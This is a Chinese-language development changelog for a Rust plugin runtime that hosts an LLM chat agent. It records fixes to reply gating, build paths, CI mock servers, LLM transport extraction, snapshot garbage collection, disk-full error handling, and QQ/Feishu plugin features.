- [x] **回复门控可配 + 群角色节点。** 门控规则从插件 `system_hint` 里硬编码的 `IS directed at you ONLY if … When in doubt, suspend` 改为**运行时策略**：`data/qq_reply_policy.json`（`qq_get/set_reply_policy`，路径解析复用 soul_store 的 `$CORDIS_FIXTURES_ROOT/../data` → cwd 相对 `data/`），每条入站消息首行下发 `[reply policy: …]`，hint 只负责「按那一行判断」。新增 `qq_get_group_roles`（`get_group_member_list` 聚合 owner/admins/member_count，owner 缺失回退 `get_group_info_ex` 的 `extInfo.groupOwnerId.memberUin`），并给 `qq_get_group_members` 补上 node_doc 且标 `agent_accessible`——10-20 那句「接口对我没开放权限」的真身是 `Agent is not allowed to call qq::qq_get_group_members`。
- [x] **构建管线去硬编码。** `fixtures/plugins/{qq,feishu,gacha,soul_store}/build.rs` 曾把 `target/debug/lib<name>.so` `cp` 到写死的 `/root/CordisClaw/fixtures/artifacts/` 并手改 index.json——在 minori checkout 里 `cargo build -p qq` 会覆盖**另一个仓库**的工件与索引。现四个 build.rs 只留 `rerun-if-changed`，工件暂存统一由 `prepare_artifacts` 负责。同类硬编码另清两处：filesystem 插件的 `base_dir()` 回落（原 `/root/CordisClaw`，注释却写「default to the process cwd」）与 qq 的 `runtime_config_path()` 回落。

**验证**：`cargo build` 零 warning；`cargo clippy --all-targets -- -D warnings` 干净；`cargo test` 全绿；行覆盖 100%（`main.rs`/`agent.rs` 文件级排除不变，新模块 `agent_toolchain.rs` 每行由 8 个单测覆盖）。新增测试：`agent_toolchain` 8 项 + 集成 `agent_toolchain_400` 2 项（含修复前必失败的反向验证）、plugin registry 22 项（含 host 层 `check_agent_accessible("/qq")`）、inbox/pending 8 项、qq 插件 22 项（含 OneBot stub 的 `group_info_ex` 回退与 transport 失败臂）。

**运维注意事项（本批踩过）**：`serve` 的 SIGTERM handler 会调 `save_draft_and_revert`——把 `fixtures/` 下 `git diff -- plugins/` 存成 `.cordis-drafts/draft-<ts>-signal.patch`，然后**回滚 `fixtures/plugins/` 里全部未提交改动**（这是为了把 agent 自迭代改坏的插件拉回干净树）。所以：

1. 重启前必须**先提交**插件侧改动，否则 `systemctl restart` 会把它们收进 draft 补丁并从工作树抹掉（本批在 14:40 的重启中真实丢过一次 qq 插件源码，靠 draft 补丁恢复）。
2. 回滚只覆盖 `plugins/`，`fixtures/artifacts/`（gitignored）不受影响——于是出现过"源码回滚了、工件还是新的"的错位：下次 `prepare-artifacts` 会用回滚后的源码重建出**旧**工件。源码恢复后要重跑 `prepare-artifacts fixtures` 再重启。

### 5.2.39 mock LLM server 空转导致 CI 4 倍变慢（2026-08-05）

**症状**：CI 从稳定的 20–23 分钟涨到 84 分钟，跳变点精确落在 5.2.38 的合并提交
`bf23d11`。

**定位**：耗时全在 `test` 一步（82 分钟里的 79 分钟；rustfmt/clippy/build 合计不到
2 分钟），其中 `tests/host_boot_session_arms.rs` 单个 suite 就占 3602.41 秒。与拆分
前的 `4bc118c` 逐 suite 对照：该 suite 4.75 秒 → 3602.41 秒，其余 suite 耗时不变
（semantics 743→648、host_coverage 87→77、host_iterate_stages 153→176），+3597 秒
完全解释了 CI 的 +61 分钟。

**根因**：5.2.38 之后 kernel 不再自带 HTTP 传输，这四个 `auto_save_*` 用例改由
`write_fake_llm_plugin` 造的假 provider 插件（Process 执行的 shell 脚本）应答，全程
不产生 HTTP 请求；但用例里的 HTTP mock server 被原样留下，成了没人拨的死脚手架。
server 线程在 accept 上空转满 CI 预算（900 秒），四个用例又都带 `#[serial]`，串行
合计 3600 秒。

**为什么一直是绿的**：超时臂静默送出一个部分（此处为空）的请求向量冒充正常结果，
而调用点写的是 `let _ = requests_rx.recv()`，把"一个请求都没抓到"这个证据丢掉。
本地也看不出来——本地 accept 预算是 30 秒而非 900 秒，suite 表现为 120 秒而不是
一小时，只像"有点慢"。

- [x] 删掉四个用例里的死 mock，`base_url` 改用具名常量 `UNUSED_LLM_BASE_URL` 占位；
  连带清理失效的 `assistant_turn` 与两个导入，并修正已与事实不符的 expect 文案
- [x] 超时臂改为 panic，消息指明缺的是第几个请求、已捕获多少、以及"可能是死脚手架"
- [x] 首次 accept 独立短预算（CI 120 秒 / 本地 30 秒）——900 秒是为"响应序列中途插入
  fixture `cargo build`"加的，那只可能发生在第 2 次及以后的 accept
- [x] 幸存的两处 `let _ = recv()` 改为断言捕获数量
- [x] 新增 `tests/mock_llm_server.rs`（4 个用例，注入毫秒级预算直接钉住超时臂与
  首次/后续预算的划分，不必真等 2 分钟）

**副产品**：超时改 panic 之后，"脚本了却没人拨的响应"会让测试直接失败，因此全量跑绿
本身就等于把仓库里全部 13 处 mock 用法审计了一遍，不需要再逐处人工核对。

### 5.2.38 LLM 传输层拆出 kernel（2026-08-05）

**动机**：配置里有 `provider: openai|deepseek`，但**全仓没有一处按它分支 wire format**
（只在 `agent.rs` 当白名单闸门用）——所谓 DeepSeek 支持就是同一套 OpenAI 格式换个
`base_url`。要接 Anthropic（wire format 不兼容）或本地模型无处下手。拆完之后换
provider = 写一个插件，`provider` 字段第一次真正有意义。

- [x] **SDK 新增 `llm` 契约模块**（C1）— `LlmCompletionRequest` / `LlmCompletion` /
  `LlmMessage` / `LlmToolCall` / `LlmStreamFrame` / `LlmTransportConfig`。这些类型
  **只以 JSON 穿过 `PluginRequest/PluginResponse.payload`**，从不作为裸结构体跨 FFI，
  因此 vtable 布局不变、`api_hash` 保持 `api_v2`、既有插件无需重建。
  `LlmCompletionRequest.body` 是不透明 `Value`：kernel 保留唯一一份请求体构造逻辑，
  wire format 差异完全封在插件内部。`LlmMessage.tool_calls` 必须结构化返回——agent
  循环在**本轮中途**就要据此分派工具，只回文本的 provider 驱动不了工具调用。
- [x] **`LlmProvider` 接缝**（C2）— `respond_inner` 从直调 `send_chat_request` 改为经
  trait。provider/sink 作**参数**而非 `AgentSession` 字段：该结构体 derive 了
  `Debug + Clone` 且会被快照序列化，塞 `dyn Trait` 会同时破坏这三者。本步行为逐字节
  不变（`DirectHttpProvider` 原样转调），把"引入接缝"与"搬走实现"拆成两个可独立
  验证的步骤。
- [x] **`llm_openai` 插件**（C3）— 传输整体搬入 `fixtures/plugins/llm_openai`。
  搬运按大括号配平精确切块、每块自检、改写只用断言过出现次数的定点替换；第一次用
  宽松正则批量改写吃掉了 `format!` 的 `{}` 占位符并破坏块边界，已推倒重来。
  三处非纯搬运的实质调整：(a) **传输层不再打印任何东西**——拆分前逐 token 的 stdout
  输出内联在 SSE 读取里，这正是 inbox/serve 关不掉流式的根因；(b) **API key 只从
  环境变量读**，契约类型刻意不带明文 key（它要序列化进 payload）；(c) 错误类型
  `RuntimeError` → `String`，插件不依赖 kernel 的错误枚举。
- [x] **kernel 接线 + token 旁路**（C4）— `llm_provider_plugin()` 照 `soul_provider()`
  扫描声明 `llm_complete` 的已加载插件；`PluginLlmProvider` 照 `PluginSoulProvider`
  构造 payload → invoke → 解析。新增 `llm_sink` 模块做 host 侧监听：TCP 回环 +
  行分隔 JSON，首帧 `{"key":...}` 握手。**这些新代码进受门槛的文件并真补到 100%**，
  没有蹭 `agent.rs` 的既有豁免——做法是把判定抽成纯函数
  （`classify_frame(line, expected_key, handshaked)`，`handshaked` 作**入参**而非内部
  状态，两种取值的所有分支都能被单测驱动；`deadline_exceeded(elapsed, budget)` 同理
  不依赖真实时钟）。
- [x] **删除内建传输**（C5）— 807 行整体删除，kernel 里 `reqwest::` /
  `chat/completions` / `Bearer` 引用归零。`AgentSession` 去掉 `client` 字段，连带
  `new`/`swap_config`/`from_snapshot` 各少一条错误臂。无插件时 `respond` 直接返回
  `NoLlmProvider`。

**为什么 kernel 不留兜底**：见 CLAUDE.md 判断标准里那条"刻意例外"——去掉 provider
插件后 agent 仍能启动、看代码、跑测试，只是不能跟模型说话；而传输高度供应商专有，
留一份 OpenAI 实现既不通用又会让 `provider` 继续名存实亡。

**为什么流式不用 dlsym 回调**（最初设想，已否决）：仓库自己的 SDK 测试
（`agent_trigger_success_branch_via_dlopened_provider` 一带）已记录
**测试二进制与 macOS 下 `dlsym(RTLD_DEFAULT)` 拿不到宿主符号**，且
`.cargo/config.toml` 的 `-Wl,-E` 只配了 `x86_64-unknown-linux-gnu`、只作用于可执行
文件（`_cordis_agent_trigger` 定义在 `main.rs`）。`agent_trigger` 在符号缺失时静默
no-op——对"可选消息注入"可接受，对流式则意味着 REPL 在测试里永远静默且不报错。
其 C 签名 `fn(*const c_char)` 也无法区分并发会话。TCP 回环没有这些问题，且本就是
仓库既有手法（mock LLM server）。

**踩到的坑：`dlopen` 下 segfault（exit=139）**。端到端跑 `invoke llm_openai
llm_complete` 直接段错误，而同样代码进程内测试 9/9 全过。gdb 回溯显示崩在
`__GI___call_tls_dtors` → `__run_exit_handlers` → `std::process::exit`：reqwest 的
blocking client 在插件 dylib 里注册了 TLS 析构函数，而 `LoadedDylibApi` 持有
`Library`、invoke 一返回就 `dlclose` → 代码段 unmap，进程退出时那些析构指针已失效。
排除过程：不是重试逻辑（进程内连发 3 次失败请求正常）、不是 `env::var`、不是 client
构造、也不是"插件里做 HTTP"本身（`web` 同样 reqwest+rustls+dlopen 且真发请求不崩，
差别在于它没让 reqwest 运行时注册 TLS 析构）。**修法**：`llm_complete` 改用
`task_node_doc`——`TASK_LIBRARIES` 对 `NodeType::Task` 的插件保持 dylib 常驻
（qq/feishu 已靠它 spawn 长期线程），dylib 不再被 dlclose。同源另修一个真 bug：
SSE 读取线程原本**故意不 join**（kernel 里原注释称其"有界且自清理"），该前提在
插件里不成立，改为外层包一圈、所有返回路径无条件 join。

**遗留**：`docs/agent/interfaces.json` 必须与 dylib 内嵌 docs 逐字段一致（loader
交叉校验），故由 `examples/dump_docs.rs` 从 `docs_value()` 单一来源生成，不手写。

### 5.2.37 snapshot 目录无界增长 + 磁盘满伪装成逻辑错误（2026-07-28）

- [x] **根因 A：staged snapshot 目录跨 hash 目录无人回收。** `default_snapshot_root`（host.rs）取 fixtures root canonical 路径的 sha256 得 `{temp_dir}/cordis-runtime-host/{hash}/`，其下每次 boot / reload / plugin-iteration attempt 建一个 `snapshot-{pid}-{nanos}/` 并 `fs::copy` 一整份插件工件（P0-15 之后不再用 hard_link，是实打实的字节拷贝，单份约 120–250 MB）。回收此前只有两条路径且都盖不住主泄漏源：`cleanup_stale_snapshot_dirs` **只扫当次 boot 解析出的那一个 hash 目录内部**，从不遍历兄弟目录；`cleanup_retired_snapshots` 只管 reload 时被退休的快照（上限 `MAX_RETIRED_SNAPSHOTS = 64`）。而集成测试每次把 fixtures 拷进新 `TempDir` → 路径不同 → 全新 hash 目录，老目录永远等不到"下次 boot 扫到它"，因为那个 hash 再也不会出现。**实测本机 `$TMPDIR/cordis-runtime-host` 累积 196 GB / 13206 个 hash 目录**（macOS 的 `$TMPDIR` 在 `/var/folders/...`，不是 `/tmp`）；远端 Linux 同症状，3 天 66 G 撑满 178 G 盘。
- [x] **根因 B：`RuntimeHost` 无 `Drop`。** live snapshot 的 staged root 没有任何路径负责，boot 后不 reload 直接退出即原地留下，叠加根因 A 成为永久孤儿。
- [x] **修复 A：新增 `cleanup_orphaned_snapshot_roots`**（host.rs，boot 时在 `cleanup_stale_snapshot_dirs` 之后调用；仅对默认 host 目录生效，配了 `runtime.snapshot_root` 的不动用户自己的目录树）。删除判据三条**全部**满足才删：目录内所有 `snapshot-{pid}-*` 的 pid 段均已死（复用 `lock_pid_is_live`，pid 探活逻辑抽成共享的 `snapshot_dir_owner_is_alive` / `is_snapshot_dir_name`）、目录 mtime 超过保留期、**且目录内无 `plugin-iteration-edit-journal.json`**。第三条是安全红线：journal 位于 hash 目录层（`snapshot-*` 之上）、是 `restore_plugin_iteration_workspace` 在 boot 时重放的崩溃恢复状态，而 sha256 单向、无法反推 fixtures root 是否还存在，因此含 journal 的目录一律保留并打印路径交人工处置（实测 335 个目录如此）。空目录不受保留期约束直接回收；`skip_root` 保证永不自删。返回 `SnapshotGcReport`（scanned / removed / bytes_reclaimed / 三类 skip）。**已知限制**（注释在案）：pid 会被 OS 复用到无关进程，此时目录被判为"仍在用"而保留（实测 67 个，持有者是 vscode 里的无关进程），属保守方向误判，mtime 条件限制其累积规模。
- [x] **修复 B：`impl Drop for RuntimeHost` + `cleanup_live_snapshot()`（幂等）。** 信号处理器走 `std::process::exit(0)` 会绕过所有 `Drop`，故 main.rs 的 ctrlc handler 在 `write_shutdown_memory()` 旁显式再调一次。
- [x] **修复 C：测试 staging 落进各自 `TempDir`。** 新增共享 helper `support::pin_private_snapshot_root`，经真实的 `discover_config_dir` 解析 config 目录并断言结果在 `TempDir` 内，再把 `runtime.snapshot_root` 以 YAML mapping 方式合并进已有 `runtime.yaml`（保留兄弟键）。覆盖 5 个测试文件的 8 个 helper。反向验证：单独回退 `host_llm_coverage.rs` 后 hash 目录数 13200→13206（每次 boot 一个），恢复后不再增长。
- [x] **修复 D：`gc` 子命令 + 保留期配置。** `cordis-runtime gc [--dry-run] [--max-age-hours=N]` 打印回收字节数与三类跳过原因；`RuntimeSettings.snapshot_retention_hours` + `RuntimeConfig::snapshot_retention()`（`None` → 24h，显式 `Some(0)` → `Duration::ZERO` 立即过期、不回落默认值，因为运维在 gc 场景写 0 就是要让全部目录可回收；极大值 `saturating_mul` 不溢出）。
- [x] **根因 C：磁盘满被降级成 `RolledBack`。** `PluginIterationRunState.stage_error` 是 `Option<String>`，`iterate_plugins` 的 10 个 stage 全部 `err.to_string()` 存字符串、丢弃类型化 `RuntimeError`，随后 `finalize_plugin_iteration` 把任何 `stage_error` 一律定成 `Ok(RolledBack)`。于是 ENOSPC 与"插件验证失败"在类型层面完全同形——2026-07-27 那次为此误查两轮（先怀疑跨平台差异、再怀疑 dylib 命名）。对比 `promote_candidate` 失败是 `return Err(err)`，只有 promote 之前的 stage 被降级，这个不对称就是修复的先例。
- [x] **修复 E：errno 保留 + 新 verdict 变体。** `RuntimeError::is_infrastructure_failure()`（core/error.rs）按错误文本识别 ENOSPC / EDQUOT / EFBIG。**判据用文本而非新增字段**：全仓 `RuntimeError::Io` 有 184 处引用 / 175 处结构体字面量构造，加必填字段的改动面不可接受，而 `io::Error::to_string()` 本身已内嵌 errno 描述，那 175 处无需改造即可被识别；cargo/rustc 的 ENOSPC 更是只以 stderr 文本形式存活（`rebuild_plugin_workspace` 把 stderr 塞进 `InvalidArgument.message`），除文本外没有别的信号。另加 `io_error_is_infrastructure()` 供仍持有 `io::Error` 的收口点做精确 raw errno 判定（`ErrorKind::StorageFull` 在 stable 未稳定）。分类结果记在 `PluginIterationRunState.stage_error_is_infrastructure`：main 的 `fail_stage` 已是所有 stage 失败的唯一收口点（`observe_plugin_iteration_failure` + 写 `stage_error`），故只在该函数里多记一次分类即可，无需再引入并行入口。错误文本本身不变，既有 substring 断言不受影响。
- [x] **修复 F：`PluginIterationFinalVerdict::InfrastructureFailure`**（线格式 `infrastructure_failure`）。各消费点行为：metrics 走新计数器 `iteration_infrastructure_failure_total`，**不**污染 `iteration_rollback_total`；`blocked_iterations` **保留**该迭代（同 Blocked），腾出磁盘后可经 `approve_blocked_iteration` 原样重试（`RolledBack` 会被摘除，因为那代表插件真没通过验证、重试同一份代码无意义）；issue status 给 `Blocked` 而非 `Open`（`Open` 读作"插件仍然坏着"，与磁盘满无关），不新增 `KernelPluginIssueStatus` 变体；`observe_plugin_iteration_failure` 在 infra 故障时直接 return，不再于 rebuild / stage_candidate 阶段凭空产生归咎插件的 `LoadFailure` issue。

**验证**：`cargo test --lib` 920 passed；20 个测试二进制 0 failed；`clippy --all-targets -D warnings` 零 warning；行覆盖 **27212/27212 = 100.0000%**（无排除注释，以非特权用户跑 `cargo-llvm-cov` 复核——root 绕过 mode 位会让权限故障注入测试体不执行，破坏 100% 门槛）。新增测试 31 项：GC 8 项（死 pid+老 mtime 删 / 活 pid 留 / 未到期留 / journal **文件**必留 / journal 同名**目录**属测试残渣照常回收 / 空目录无视 mtime / skip_root 不自删 / dry-run 只报不删 / retention=0 立即过期 / `host_root` 与 hash 目录不可 read_dir 及非目录项均安全跳过 / mtime 取不到时保守判"不老" / `dir_size_bytes` 不跟随符号链接）、退出回收 3 项（`Drop` 回收 live staged root、`cleanup_live_snapshot` 幂等、`staged_artifact_root_is_removable` 拒绝空路径与树外路径）、错误分类 4 项（ENOSPC/EDQUOT/EFBIG 文本、大小写无关、cargo stderr 与 `AutoUpdateVerifyFailed` 变体、普通编译错与非文本承载变体不误判）、verdict 2 项（经新增 `TEST_ITERATION_ENOSPC_INJECTION` 注入 seam 断言 `InfrastructureFailure` + errno 文本存活 + rollback 计数未增 + 无 LoadFailure issue + 仍可重试；**回归护栏**断言策略拦截这类真实失败仍判 `RolledBack` 且仍计入 rollback）、retention 配置 4 项、CLI flag 解析 5 项、GC 竞态与锁 3 项（刚建的空目录必须保留 / 持 staging 锁时跳过且锁文件不残留 / `flock` 返回码两个方向）。

**一个被 CI 抓出来的真竞态**（首版 PR 的 `ci` job 失败）：boot 时的跨目录 GC 删掉了另一个**并发 boot 进程刚 mkdir、还没 stage 进文件**的 hash 目录，那边随后 rename 报 ENOENT。根因是首版那条"空目录没有字节可丢、不必等保留期"的捷径——空目录此刻既没有 `snapshot-{pid}-*` 可供 pid 探活，又绕过了 mtime 闸门。两道修复：(a) 保留期对空目录同样生效；(b) 新增 `snapshot_staging_lock`，boot 期间持排他 flock、GC 用非阻塞 `LOCK_EX|LOCK_NB` 试锁，拿不到就跳过。只有 (a) 是概率性的——把保留期配成 0（`--max-age-hours=0`，运维清盘的合理用法）就会立刻退化回同一个竞态，锁把它变成确定性排除。锁文件放在 hash 目录**同级**（`{hash}.lock`）而非内部：GC 会 `remove_dir_all` 整个目录，锁文件在里面会被一并 unlink、互斥失效。

**实测效果**：`gc` 在真实积压上 **196 GB → 249 MB**，保留 335 个含 journal 目录、67 个 pid 复用目录、7 个未到期目录；可用空间 567 GiB → 636 GiB。

**遗留**（未在本批修）：
- `verifier.rs` 的 `tests_passed` / `safety_checks_passed` 只看 `.success` 布尔，盘满的 `cargo check` 与插件编译错仍同形；`CommandCheckResult` 已结构化保留 stderr，后续可在此加 infra 嗅探。
- ~~`unregister_task_library` 生产环境只有 `reload_subtree` 一个调用点~~ **已修（2026-11-26）**：改名为 `unload_plugin_library`，`reload_subtree` 与 `reload_internal`（移除/文档变更的插件）都会调用它；有卸载许可且 join 干净的旧 dylib 会真正释放。

### 5.2.36 minori 生产分支定向移植（port-minori-fixes 批，2026-07-24）

minori 是 2026-04-17 从主线分叉的生产分支（QQ 线上运营，事件走 Napcat 的 ws 端口）。本批把 minori 上验证过的 6 项能力**定向移植**回主仓库，而非整分支 merge——minori 与主线分叉后各自演进（主线走了 P0-40 安全硬化 + 覆盖率补测两大轮），全量 merge 会引入大量与主线不兼容的历史；因此逐项挑取、在主线当前接口上重新接线。6 项：

- [x] **qq `qq_ws_serve` Task 节点**（qq lib.rs）— 新增 tungstenite WebSocket **服务器**，接收 OneBot v11 事件（线上 Napcat 走 ws 端口而非 HTTP 回调）。`qq_ws_serve` 声明为 Task 节点，start 起监听线程、stop 关 listener 并 join 线程实现优雅停机；bind 竞态处理按 ead1241 语义但更彻底——**同步 bind 成功后把已绑定的 `TcpListener` 直接交给服务线程**（而非释放探测 listener 再由线程重新 bind），从根本上消除检查与服务之间的重绑窗口；bind 失败即返回 Err，`WS_SERVER_RUNNING` 标志仅在 bind 成功后置位，重复 start 幂等（已运行则直接返回 Ok，不重复 bind）。**出站仍走 HTTP API**（`onebot_send_group_msg` 等不变）。新增不消耗 token 的 WS 链路 e2e 脚本 `scripts/qq_ws_e2e_verify.sh`（配套 `scripts/send_onebot_ws_event.sh` 构造并推送 ws 事件帧）。此项闭合了 5.8 里"WebSocket 反向连接（当前仅 HTTP client）"待办——注意主线此前在 P1-40（见 5.2.12）移除的是**未接线的 WS 反连死代码**（`start_ws_server` / `handle_ws_connection` 73 行 + tungstenite 依赖，从未挂到任何节点），本批重新引入的是**完整接线**的版本（挂到 `qq_ws_serve` Task 节点、有 start/stop 生命周期、有 e2e 验证）。
- [x] **serve inbox 批次边界标记**（main.rs inbox）— 入站批次的正文用**渠道中立**标记 `CURRENT_INCOMING_BATCH_START` / `CURRENT_INCOMING_BATCH_END` 包裹，并附加指令"只把当前批次当作请求；若当前批次不针对你则 suspend"。防止 agent 把历史消息误当当前请求。qq 插件 `system_hint` 并入同一条反幻觉规则。**与 minori 原版的偏离**：minori 用 QQ 专属标记文案，本批改为渠道中立标记，遵循 runtime inbox 不感知具体协议的 Kernel/Plugin 边界原则。包裹只发生在 `agent_send` 发送点；spill / pending 落盘的是**原始未包裹**文本。
- [x] **serve inbox agent 回复只消费首个 JSON 值**（main.rs inbox）— agent 输出的 JSON 解析从"整串解析"改为经 `serde_json::Deserializer` 只消费**首个** JSON 值，容忍尾随杂质（agent 在 JSON 后追加的解释文本不再导致解析失败）。
- [x] **内核自省工具不写入跨轮持久化历史**（agent 会话历史）— `get_runtime_status` / `list_plugins` / `list_nodes` / `get_kernel_status` / `get_kernel_issues` 五个内核自省工具的 tool call/result 对不进入跨轮持久化的会话历史。这些是瞬时状态查询，写入历史只会膨胀 token 且对后续轮次无价值。
- [x] **workspace 启用 serde_json `preserve_order`**（根 Cargo.toml）— 打开 serde_json 的 `preserve_order` feature，JSON 对象的键序与插入序一致（此前 BTreeMap 序）。对外输出的 JSON（interfaces.json / index.json / envelope / agent 工具结果）键序稳定可读。
- [x] **reload 路径 Task stop 收尾**（host.rs，对应 minori commit `1dfd191`）— Task 节点 stop 返回 `ok=false` 时输出诊断日志（此前静默忽略）；`stop_plugin_services` 三处调用统一为 timed 变体（`stop_plugin_services_timed`，带超时），与 `reload_subtree` 一致，避免行为不一致的未超时停机路径。

**验证**：qq WS 链路经 `scripts/qq_ws_e2e_verify.sh` 分段验证（不消耗 token）；各项配套单测随代码 teammate 落地；主 workspace `cargo build` / `test` / `clippy --all-targets -- -D warnings` 全绿。

### 5.2.35 飞书媒体消息 + 资源节点扩展 + vision 本地 path（2026-07-23）

此前飞书插件只解析 text 消息：`parse_message_event` 只读 `content["text"]`，image/post/file/audio/media/sticker 消息解析出空文本后被 `should_process` 过滤，静默丢弃（QQ 插件同期已有 `[image: url]` 占位符）。且飞书资源不是公开 URL（下载需 `GET /im/v1/messages/{message_id}/resources/{file_key}` + tenant token），vision 的 `download_image` 不带 auth header，无法直接接力。本批闭合：

- [x] **入站媒体解析**（feishu lib.rs）— `IncomingMessage` 新增 `message_type` / `has_media`；`extract_content(message_type, content)` 纯函数按类型生成占位符：`[image file_key=...]`、`[file file_key=... name="..."]`、`[audio file_key=... duration=...ms]`、`[video file_key=... name="..."]`、`[sticker file_key=...]`；post 富文本经 `render_post` 抽取 title/text/a/at 文本 + 内嵌 img 占位符；未知类型转发 `[unsupported message_type=...]` 不再丢弃。`should_process` 改收 `&IncomingMessage`（文本规则 || has_media）。媒体消息的 envelope display 前缀注入 `msg=<message_id>`（纯文本与 cardaction 合成 id 不注入），envelope JSON 增带 `message_type`/`has_media`。
- [x] **6 个新 agent 可见节点** — `feishu_fetch_resource`（下载资源到 temp 文件，返回 path/size/mime，可选 ≤1MB base64；image 类 `type=image`，file/audio/video/sticker `type=file`）、`feishu_fetch_image`（强制 type=image 的别名）、`feishu_send_image`（path 上传经 canonicalize 限制 temp 目录内，或直接 image_key；multipart 上传 `POST /im/v1/images` 后发 `msg_type=image`）、`feishu_get_message`、`feishu_get_chat_info`、`feishu_list_chats`。统一 20MB 上限（`MAX_RESOURCE_BYTES`）；下载成功体为原始字节，仅对 JSON 错误体（content-type / 首字节 `{`）解析报错；`cardaction:` 合成 id 前置拒绝。`declared_nodes` 3→9。
- [x] **vision 本地 path 入参** — `vision_ocr`/`vision_describe` 新增 `path`（与 `url` 严格二选一），`read_local_image` canonicalize 两侧（macOS /tmp、/var/folders symlink）后要求位于系统 temp 目录下，先 `metadata().len()` 检查 20MB 再读。链路：占位符 → `feishu_fetch_resource` 得 path → `vision_ocr`/`vision_describe(path)`；说明写入 feishu `system_hint`。
- [x] **clippy 1.97 存量新 lint 清零** — gacha/qq build.rs `&[..]`→`[..]`、filesystem question_mark/unnecessary closure、shell derive Default、web doc 缩进/format 冗余引用、qq redundant pattern matching。

**验证**：feishu 40 单测（原 25 + 新 15：各类型占位符/post 渲染/should_process 放行/envelope msg= 注入与纯文本回归/extract_content 畸形容错/cardaction 拒绝/guess_ext/temp 路径唯一性/multipart body）+ vision 6 单测（temp 外路径拒绝/正常读回/缺失与互斥分支）；两 workspace `cargo build`/`test`/`clippy --all-targets -- -D warnings` 全绿；`prepare-artifacts`（7 个工件重建）+ `sync-plugin-docs` 再生 interfaces.json。

**待办**：真机验证飞书图片收发（需真实凭证）；音频/视频下载后的理解链路（现只有 OCR/describe 两个图片消费端）。

### 5.2.34 群聊身份修复 + session 内存终结清理（2026-07-22）

Review 交叉验证在 J-P 批（5.2.32）落地后发现三处 runtime bug，本批闭合：

- [x] **H1 群聊 soul 错位**（host.rs `refresh_session_soul` + inbox）— 群聊里一条 session 服务多个发言者，此前 session 的 `soul_key` 在建会话时冻结成首个发言者的身份，后续别人发言仍套着第一个人的 persona。修复：新增 `refresh_session_soul(&self, session_id: &str, soul_key: &str) -> Result<(), RuntimeError>`（`get_mut` session → `set_soul_key`；未知 sid 返回 `AgentSessionNotFound`）；inbox 每批 send 前把 session 的 `soul_key` 刷成**最近发言者**的。persona overlay（system prompt 的 `--- Persona ---` 段）每轮从 `session.soul_key` 重建，`set_soul` 工具也读同一个 key，刷新后两者同时对齐。**残余取舍**：一批内非 last 成员的 `set_soul` 意图会落到 last 发言者的 soul；`profile`（LLM 端点）仍保持 session 起点不随刷新变，改 profile 需 `/reset`（与 5.2.32 O 批"profile 变更 /reset 后生效"一致，此处只精修 persona 随发言者刷新）。
- [x] **H2 session 内存/磁盘泄漏**（host.rs `drop_session`）— 会话结束/淘汰时只清了 `agent_sessions`，`pending_session_actions`、`profile_fallback` 两张 map 与磁盘快照残留。修复：新增 `drop_session(&self, session_id: &str)` 一把清三张 map（`agent_sessions` / `pending_session_actions` / `profile_fallback`）+ `delete_session_snapshot`，**幂等**；`/reset`、LRU 淘汰、`plugin_iteration` 收尾全部改走 `drop_session`。配套 `#[doc(hidden)] debug_session_map_sizes() -> (usize, usize, usize)`（顺序 = agent_sessions, pending_session_actions, profile_fallback）供测试断言。
- [x] **M2 命令/普通消息混批**（inbox）— 一批消息此前整批走同一条路径，`/`命令与普通消息混在一起、命令的 ctx 身份取整批而非各自发送者。修复：inbox 逐条划分命令/普通消息，命令**逐条 dispatch**（各自 envelope 的 ctx，身份修正为各自发送者），普通消息重组 batch 送 agent；**纯命令批不碰 pending**（不触发 spill/重放）。

**验证**：集成测试 `refresh_session_soul_switches_persona_scope`（双轮 mock server + request body 断言 persona 切换、未知 sid 报错）、`drop_session_evicts_memory_and_disk`（`debug_session_map_sizes` (2,0,2)→(1,0,1) + 磁盘快照删除 + `AgentSessionNotFound` + 幂等）、`command_router_dispatch_table`（表驱动覆盖 /status /help /soul /reset /未知 + 空 soul_key 不泄漏他人 persona）。

### 5.2.33 Loader dylib 平台门控 + 测试跨平台策略（2026-07-22）

Review 交叉验证发现 loader 对 dylib 工件的两处静默失效，本批闭合：

- [x] **dylib target_triple 预检**（loader.rs）— dylib 条目在 staging/dlopen 之前比对 `entry.abi_fingerprint.target_triple` 与宿主 triple（`cordis_plugin_sdk::CORDIS_TARGET`，SDK build.rs 注入的编译期常量），不匹配 → `Unavailable(AbiMismatch)` + required 传播。此前 target 比对只在 Json 分支存在，跨平台 checkout（macOS 上的 linux .so）会被误标 Loaded、首次 invoke 才炸。
- [x] **read_plugin_docs 吞错闭合**（P2-34 根因）— 见 5.2.15 P2-34 条目更新；triple 预检兜住架构不符后，走到 docs 读取仍失败的 dylib 是真实故障，标 `Unavailable(SymbolMissing)`，不再回落 cached docs 假装 Loaded。Ok 分支的 docs-drift 自愈（dylib docs 为 ground truth）保持不变。
- [x] **测试跨平台策略** — fixtures 的 21 个 `.so` 全部是 `x86_64-unknown-linux-gnu` 预构建工件（in-repo 提交，index.json 记录 triple）。既有语义:`RuntimeHost::boot` 只要任一插件 Unavailable 即整体失败（host.rs `build_snapshot_with_staged_root`），因此非 Linux 宿主上所有依赖真实 fixtures 的测试改为经 `support::linux_dylib_artifacts_available()` 声明式 skip（打印 `[skip]` 日志）;Linux CI 上门控恒真、全部实际执行。**权威测试判定在 Linux 侧**;macOS 本机 `cargo test` 现在全绿（真实执行纯内存/语义测试，声明式跳过 dylib 测试）。
- [x] **soul_store 测试软跳过删除** — `soul_store_plugin_overrides_file_provider` 原有的 registry 成员资格 guard（恒真、失效）删除;Linux 上该测试从此硬断言 souls.db/souls/*.json，soul_store 加载回归不再静默绿。
- [x] **tooling.rs 存量失效闭合** — `package_resolver_allows_new_dylib_child_without_generated_agent_docs` 自 P1-48 起在 Linux 上一直失败（测试构造的临时插件缺 P1-48 要求的 `allow_generated_docs = true` 显式 opt-in），本批补上;Linux 远端全量 `cargo test` 恢复全绿。
